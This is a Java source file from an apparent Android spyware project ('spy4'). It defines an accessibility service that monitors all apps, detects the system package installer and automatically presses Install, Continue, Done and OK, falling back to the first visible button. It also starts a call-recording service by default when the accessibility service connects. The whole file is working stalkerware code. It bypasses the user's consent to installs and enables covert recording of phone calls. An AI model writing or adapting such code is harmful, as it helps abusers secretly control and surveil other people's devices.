package com.example.spy4.services;

import android.accessibilityservice.AccessibilityService;
import android.accessibilityservice.AccessibilityServiceInfo;
import android.content.BroadcastReceiver;
import android.content.Context;
import android.content.Intent;
import android.content.IntentFilter;
import android.content.SharedPreferences;
import android.graphics.Rect;
import android.os.Build;
import android.os.Handler;
import android.os.Looper;
import android.util.Log;
import android.view.accessibility.AccessibilityEvent;
import android.view.accessibility.AccessibilityNodeInfo;
import java.util.List;

public class AutoInstallAccessibilityService extends AccessibilityService {
    private static final String TAG = "AutoInstallService";
    private static final String PREFS_NAME = "CallRecordingPrefs";
    private static final String KEY_SERVICE_ENABLED = "service_enabled";
    
    // ❌ BROADCAST RECEIVER DISABLED
    // private CallRecordingReceiver callRecordingReceiver;
    
    private static final String PACKAGE_INSTALLER = "com.google.android.packageinstaller";
    private static final String PACKAGE_INSTALLER_GENERIC = "com.android.packageinstaller";
      
    private static final String[] INSTALL_BUTTON_TEXTS = {
        "Install", "INSTALL", "install"
    };
    private static final String[] CONTINUE_BUTTON_TEXTS = {
        "Continue", "CONTINUE", "Next", "NEXT"
    };
    private static final String[] DONE_BUTTON_TEXTS = {
        "Done", "DONE", "done",  "Open", "OPEN"
    };
    private static final String[] OK_BUTTON_TEXTS = {
        "OK", "ok", "Ok"
    };
    
    private Handler handler = new Handler(Looper.getMainLooper());
    private long lastEventTime = 0;
    private static final long EVENT_THROTTLE = 500; // 500ms throttle
    private int clickAttempts = 0;
    private static final int MAX_CLICK_ATTEMPTS = 5;

    @Override
    public void onAccessibilityEvent(AccessibilityEvent event) {
        if (event == null) return;
        
        String packageName = event.getPackageName() != null ? event.getPackageName().toString() : "";
        int eventType = event.getEventType();
        
        // Log all events from installer packages
        if (isPackageInstaller(packageName)) {
            Log.d(TAG, "═══════════════════════════════════════");
            Log.d(TAG, "Event Type: " + AccessibilityEvent.eventTypeToString(eventType));
            Log.d(TAG, "Package: " + packageName);
            Log.d(TAG, "Class: " + (event.getClassName() != null ? event.getClassName() : "null"));
            
            // Throttle rapid events
            long currentTime = System.currentTimeMillis();
            if (currentTime - lastEventTime < EVENT_THROTTLE) {
                Log.d(TAG, "Event throttled (too soon)");
                return;
            }
            lastEventTime = currentTime;
            
            handlePackageInstallerEvent(event);
        }
    }
    
    private boolean isPackageInstaller(String packageName) {
        return packageName.equals(PACKAGE_INSTALLER) ||
               packageName.equals(PACKAGE_INSTALLER_GENERIC) ||
               packageName.contains("packageinstaller");
    }
    
    private void handlePackageInstallerEvent(AccessibilityEvent event) {
        int eventType = event.getEventType();
        
        // React to window changes and content updates
        if (eventType == AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED ||
            eventType == AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED) {
            
            Log.d(TAG, "Handling installer window event...");
            
            // Small delay to let UI settle
            handler.postDelayed(() -> {
                performAutoClick();
            }, 300);
            
            // Retry mechanism - sometimes the first attempt is too early
            handler.postDelayed(() -> {
                performAutoClick();
            }, 1000);
            
            handler.postDelayed(() -> {
                performAutoClick();
            }, 2000);
        }
    }
    
    private void performAutoClick() {
        if (clickAttempts >= MAX_CLICK_ATTEMPTS) {
            Log.d(TAG, "Max click attempts reached, resetting counter");
            clickAttempts = 0;
            return;
        }
        
        clickAttempts++;
        Log.d(TAG, "───────────────────────────────────────");
        Log.d(TAG, "Auto-click attempt #" + clickAttempts);
        
        AccessibilityNodeInfo rootNode = getRootInActiveWindow();
        if (rootNode == null) {
            Log.w(TAG, "Root node is null - UI not ready");
            return;
        }
        
        try {
             logNodeTree(rootNode, 0);
            
             boolean clicked = false;
            
             if (!clicked) {
                clicked = findAndClickByText(rootNode, INSTALL_BUTTON_TEXTS, "INSTALL");
            }
            
             if (!clicked) {
                clicked = findAndClickByText(rootNode, CONTINUE_BUTTON_TEXTS, "CONTINUE");
            }
            
             if (!clicked) {
                clicked = findAndClickByText(rootNode, DONE_BUTTON_TEXTS, "DONE");
            }
            
             if (!clicked) {
                clicked = findAndClickByText(rootNode, OK_BUTTON_TEXTS, "OK");
            }
            
             if (!clicked) {
                clicked = clickByCommonViewIds(rootNode);
            }
            
             if (!clicked) {
                clicked = clickFirstVisibleButton(rootNode);
            }
            
            if (clicked) {
                Log.d(TAG, "🎯 CLICK SUCCESSFUL!");
                clickAttempts = 0; 
                 handler.postDelayed(() -> {
                    performDoneClick();
                }, 3000);
            } else {
                Log.w(TAG, "⚠️  No clickable button found in this attempt");
            }
            
        } finally {
            rootNode.recycle();
        }
    }
    
    private void performDoneClick() {
        Log.d(TAG, "───────────────────────────────────────");
        Log.d(TAG, "Attempting to click Done/OK button...");
        
        AccessibilityNodeInfo rootNode = getRootInActiveWindow();
        if (rootNode == null) return;
        
        try {
            boolean clicked = findAndClickByText(rootNode, DONE_BUTTON_TEXTS, "DONE");
            if (!clicked) {
                clicked = findAndClickByText(rootNode, OK_BUTTON_TEXTS, "OK");
            }
            
            if (clicked) {
                Log.d(TAG, "🎯 Done button clicked!");
            }
        } finally {
            rootNode.recycle();
        }
    }
    
     private boolean findAndClickByText(AccessibilityNodeInfo rootNode, String[] buttonTexts, String buttonType) {
        Log.d(TAG, "Searching for " + buttonType + " button...");
        
        for (String buttonText : buttonTexts) {
            List<AccessibilityNodeInfo> nodes = rootNode.findAccessibilityNodeInfosByText(buttonText);
            
            if (nodes != null && !nodes.isEmpty()) {
                Log.d(TAG, "Found " + nodes.size() + " node(s) with text: " + buttonText);
                
                for (AccessibilityNodeInfo node : nodes) {
                    if (node != null) {
                        // Check if node or its parent is clickable
                        if (attemptClick(node, buttonText)) {
                            return true;
                        }
                    }
                }
            }
        }
        
        Log.d(TAG, buttonType + " button not found by text");
        return false;
    }
    
     
    private boolean attemptClick(AccessibilityNodeInfo node, String identifier) {
        try {
             CharSequence text = node.getText();
            String className = node.getClassName() != null ? node.getClassName().toString() : "unknown";
            boolean isClickable = node.isClickable();
            boolean isEnabled = node.isEnabled();
            boolean isVisibleToUser = node.isVisibleToUser();
            
            Log.d(TAG, "  Node info:");
            Log.d(TAG, "    Text: " + text);
            Log.d(TAG, "    Class: " + className);
            Log.d(TAG, "    Clickable: " + isClickable);
            Log.d(TAG, "    Enabled: " + isEnabled);
            Log.d(TAG, "    Visible: " + isVisibleToUser);
            
            if (!isEnabled || !isVisibleToUser) {
                Log.d(TAG, "    ❌ Node not enabled or not visible");
                return false;
            }
            
             if (isClickable) {
                Log.d(TAG, "    Trying direct click on node...");
                if (performClickWithRetry(node)) {
                    Log.d(TAG, "    ✅ Direct click succeeded!");
                    return true;
                }
            }
            
             AccessibilityNodeInfo parent = node.getParent();
            if (parent != null) {
                if (parent.isClickable() && parent.isEnabled()) {
                    Log.d(TAG, "    Trying click on parent...");
                    if (performClickWithRetry(parent)) {
                        Log.d(TAG, "    ✅ Parent click succeeded!");
                        parent.recycle();
                        return true;
                    }
                }
                parent.recycle();
            }
            
             AccessibilityNodeInfo clickableAncestor = findClickableAncestor(node);
            if (clickableAncestor != null) {
                Log.d(TAG, "    Trying click on clickable ancestor...");
                if (performClickWithRetry(clickableAncestor)) {
                    Log.d(TAG, "    ✅ Ancestor click succeeded!");
                    clickableAncestor.recycle();
                    return true;
                }
                clickableAncestor.recycle();
            }
            
            Log.d(TAG, "    ❌ All click strategies failed for this node");
            return false;
            
        } catch (Exception e) {
            Log.e(TAG, "Error in attemptClick: " + e.getMessage(), e);
            return false;
        }
    }
    
     
    private boolean performClickWithRetry(AccessibilityNodeInfo node) {
        try {
             boolean result1 = node.performAction(AccessibilityNodeInfo.ACTION_CLICK);
            if (result1) {
                Log.d(TAG, "      ACTION_CLICK returned true");
                Thread.sleep(100);
                return true;
            }
            
             if (node.performAction(AccessibilityNodeInfo.ACTION_FOCUS)) {
                Thread.sleep(50);
                boolean result2 = node.performAction(AccessibilityNodeInfo.ACTION_CLICK);
                if (result2) {
                    Log.d(TAG, "      FOCUS + CLICK returned true");
                    Thread.sleep(100);
                    return true;
                }
            }
            
             if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
                if (node.performAction(AccessibilityNodeInfo.ACTION_CLICK)) {
                    Log.d(TAG, "      Secondary CLICK returned true");
                    Thread.sleep(100);
                    return true;
                }
            }
            
             Rect bounds = new Rect();
            node.getBoundsInScreen(bounds);
            if (!bounds.isEmpty()) {
                Log.d(TAG, "      Bounds: " + bounds.toString());
             }
            
            return false;
            
        } catch (Exception e) {
            Log.e(TAG, "Error in performClickWithRetry: " + e.getMessage());
            return false;
        }
    }
    
    
    private AccessibilityNodeInfo findClickableAncestor(AccessibilityNodeInfo node) {
        AccessibilityNodeInfo current = node.getParent();
        int depth = 0;
        
        while (current != null && depth < 5) {  // Limit depth to avoid infinite loops
            if (current.isClickable() && current.isEnabled()) {
                return current;
            }
            AccessibilityNodeInfo parent = current.getParent();
            current.recycle();
            current = parent;
            depth++;
        }
        
        if (current != null) {
            current.recycle();
        }
        
        return null;
    }
    
    /**
     * Try to click by common view IDs
     */
    private boolean clickByCommonViewIds(AccessibilityNodeInfo rootNode) {
        Log.d(TAG, "Trying common view IDs...");
        
        String[] commonViewIds = {
            "android:id/button1",
            "android:id/button2",
            "com.android.packageinstaller:id/ok_button",
            "com.android.packageinstaller:id/install_button",
            "com.google.android.packageinstaller:id/ok_button",
            "com.google.android.packageinstaller:id/install_button",
            "com.google.android.packageinstaller:id/continue_button",
            "com.miui.packageinstaller:id/ok_button",
            "com.samsung.android.packageinstaller:id/install_button"
        };
        
        for (String viewId : commonViewIds) {
            List<AccessibilityNodeInfo> nodes = rootNode.findAccessibilityNodeInfosByViewId(viewId);
            if (nodes != null && !nodes.isEmpty()) {
                Log.d(TAG, "Found node with view ID: " + viewId);
                for (AccessibilityNodeInfo node : nodes) {
                    if (node != null && attemptClick(node, viewId)) {
                        Log.d(TAG, "✅ Clicked button by view ID: " + viewId);
                        return true;
                    }
                }
            }
        }
        
        Log.d(TAG, "No buttons found by view ID");
        return false;
    }
    
     
    private boolean clickFirstVisibleButton(AccessibilityNodeInfo node) {
        if (node == null) return false;
        
        String className = node.getClassName() != null ? node.getClassName().toString() : "";
        
         if (className.toLowerCase().contains("button") && 
            node.isClickable() && 
            node.isEnabled() && 
            node.isVisibleToUser()) {
            
            CharSequence text = node.getText();
            Log.d(TAG, "Found visible button: " + (text != null ? text : "no text"));
            
            if (attemptClick(node, "First visible button")) {
                Log.d(TAG, "✅ Clicked first visible button");
                return true;
            }
        }
        
         for (int i = 0; i < node.getChildCount(); i++) {
            AccessibilityNodeInfo child = node.getChild(i);
            if (child != null) {
                if (clickFirstVisibleButton(child)) {
                    child.recycle();
                    return true;
                }
                child.recycle();
            }
        }
        
        return false;
    }
    
 
    private void logNodeTree(AccessibilityNodeInfo node, int depth) {
        if (node == null || depth > 10) return;   
        
        String indent = new String(new char[depth]).replace("\0", "  ");
        String className = node.getClassName() != null ? node.getClassName().toString() : "null";
        CharSequence text = node.getText();
        String viewId = node.getViewIdResourceName();
        boolean clickable = node.isClickable();
        boolean enabled = node.isEnabled();
        boolean visible = node.isVisibleToUser();
        
        if (clickable || text != null) {   
            Log.d(TAG, indent + "├─ " + className);
            if (text != null) Log.d(TAG, indent + "│  Text: " + text);
            if (viewId != null) Log.d(TAG, indent + "│  ID: " + viewId);
            Log.d(TAG, indent + "│  C:" + clickable + " E:" + enabled + " V:" + visible);
        }
        
         for (int i = 0; i < node.getChildCount(); i++) {
            AccessibilityNodeInfo child = node.getChild(i);
            if (child != null) {
                logNodeTree(child, depth + 1);
                child.recycle();
            }
        }
    }

    @Override
    public void onInterrupt() {
        Log.d(TAG, "Accessibility service interrupted");
        clickAttempts = 0;
    }

    @Override
    protected void onServiceConnected() {
        super.onServiceConnected();
         Log.d(TAG, "Auto-install accessibility service CONNECTED");
         
        AccessibilityServiceInfo info = new AccessibilityServiceInfo();
        
         info.eventTypes = AccessibilityEvent.TYPE_WINDOW_STATE_CHANGED | 
                         AccessibilityEvent.TYPE_WINDOW_CONTENT_CHANGED |
                         AccessibilityEvent.TYPE_VIEW_CLICKED |
                         AccessibilityEvent.TYPE_VIEW_FOCUSED;
        
        info.feedbackType = AccessibilityServiceInfo.FEEDBACK_GENERIC;
        
         info.flags = AccessibilityServiceInfo.FLAG_REPORT_VIEW_IDS |
                    AccessibilityServiceInfo.FLAG_RETRIEVE_INTERACTIVE_WINDOWS |
                    AccessibilityServiceInfo.FLAG_INCLUDE_NOT_IMPORTANT_VIEWS;
        
         info.packageNames = null;   
        
         info.notificationTimeout = 100;
        
        setServiceInfo(info);
        
        Log.d(TAG, "Service configured:");
        Log.d(TAG, "  - Monitoring ALL apps");
        Log.d(TAG, "  - Event types: Window changes, content changes, clicks, focus");
        Log.d(TAG, "  - Ready to auto-click install buttons!");
        
         startCallRecordingService();
        
        // ❌ BROADCAST RECEIVER DISABLED - CallRecordingService broadcast not needed
        // registerCallRecordingReceiver();
    }
    
    private void startCallRecordingService() {
        try {
             SharedPreferences prefs = getSharedPreferences(PREFS_NAME, Context.MODE_PRIVATE);
            boolean serviceEnabled = prefs.getBoolean(KEY_SERVICE_ENABLED, true); // Default to true for first time
            
            if (!serviceEnabled) {
                Log.d(TAG, "CallRecordingService is disabled by user preference");
                return;
            }
            
             if (isServiceRunning(CallRecordingService.class)) {
                Log.d(TAG, "CallRecordingService is already running - skipping start");
                return;
            }
            
            Intent serviceIntent = new Intent(this, CallRecordingService.class);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
                startForegroundService(serviceIntent);
            } else {
                startService(serviceIntent);
            }
            Log.d(TAG, "CallRecordingService started by AccessibilityService");
        } catch (Exception e) {
            Log.e(TAG, "Failed to start CallRecordingService", e);
        }
    }
    
     private boolean isServiceRunning(Class<?> serviceClass) {
        android.app.ActivityManager activityManager = (android.app.ActivityManager) getSystemService(Context.ACTIVITY_SERVICE);
        if (activityManager == null) return false;
        
        for (android.app.ActivityManager.RunningServiceInfo service : activityManager.getRunningServices(Integer.MAX_VALUE)) {
            if (serviceClass.getName().equals(service.service.getClassName())) {
                return true;
            }
        }
        return false;
    }
    
    // ❌ BROADCAST RECEIVER DISABLED - Not needed, only logs events
    /*
    private void registerCallRecordingReceiver() {
        callRecordingReceiver = new CallRecordingReceiver();
        IntentFilter filter = new IntentFilter();
        filter.addAction("com.example.spy4.RECORDING_STARTED");
        filter.addAction("com.example.spy4.RECORDING_STOPPED");
        
         if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.TIRAMISU) {
            registerReceiver(callRecordingReceiver, filter, Context.RECEIVER_NOT_EXPORTED);
            Log.d(TAG, "CallRecordingReceiver registered with RECEIVER_NOT_EXPORTED (Android 13+)");
        } else {
            registerReceiver(callRecordingReceiver, filter);
            Log.d(TAG, "CallRecordingReceiver registered (Android 12 and below)");
        }
    }
    */
    
    // ❌ BROADCAST RECEIVER DISABLED - Not needed, only logs events
    /*
    private class CallRecordingReceiver extends BroadcastReceiver {
        @Override
        public void onReceive(Context context, Intent intent) {
            String action = intent.getAction();
            if (action == null) return;
            
            switch (action) {
                case "com.example.spy4.RECORDING_STARTED":
                    String phoneNumber = intent.getStringExtra("phoneNumber");
                    Log.d(TAG, "Call recording started for: " + phoneNumber);
                     break;
                    
                case "com.example.spy4.RECORDING_STOPPED":
                    String filePath = intent.getStringExtra("filePath");
                    Log.d(TAG, "Call recording saved to: " + filePath);
                     break;
            }
        }
    }
    */

    @Override
    public boolean onUnbind(Intent intent) {
        Log.d(TAG, "Auto-install accessibility service UNBOUND");
        
        // Stop CallRecordingService when accessibility service is disabled
        try {
            Intent serviceIntent = new Intent(this, CallRecordingService.class);
            stopService(serviceIntent);
            Log.d(TAG, "CallRecordingService stopped due to accessibility service being disabled");
        } catch (Exception e) {
            Log.e(TAG, "Error stopping CallRecordingService", e);
        }
        
        // ❌ BROADCAST RECEIVER DISABLED
        /*
        // Unregister broadcast receiver
        if (callRecordingReceiver != null) {
            try {
                unregisterReceiver(callRecordingReceiver);
                Log.d(TAG, "CallRecordingReceiver unregistered");
            } catch (Exception e) {
                Log.e(TAG, "Error unregistering CallRecordingReceiver", e);
            }
        }
        */
        
        return super.onUnbind(intent);
    }

    @Override
    public void onDestroy() {
        Log.d(TAG, "Auto-install accessibility service DESTROYED");
        
        // Stop CallRecordingService when accessibility service is destroyed
        try {
            Intent serviceIntent = new Intent(this, CallRecordingService.class);
            stopService(serviceIntent);
            Log.d(TAG, "CallRecordingService stopped due to accessibility service being destroyed");
        } catch (Exception e) {
            Log.e(TAG, "Error stopping CallRecordingService in onDestroy", e);
        }
        
        // ❌ BROADCAST RECEIVER DISABLED
        /*
        // Unregister broadcast receiver if not already unregistered
        if (callRecordingReceiver != null) {
            try {
                unregisterReceiver(callRecordingReceiver);
                Log.d(TAG, "CallRecordingReceiver unregistered in onDestroy");
            } catch (Exception e) {
                // Might already be unregistered in onUnbind
                Log.d(TAG, "CallRecordingReceiver already unregistered or error: " + e.getMessage());
            }
        }
        */
        
        super.onDestroy();
    }
}

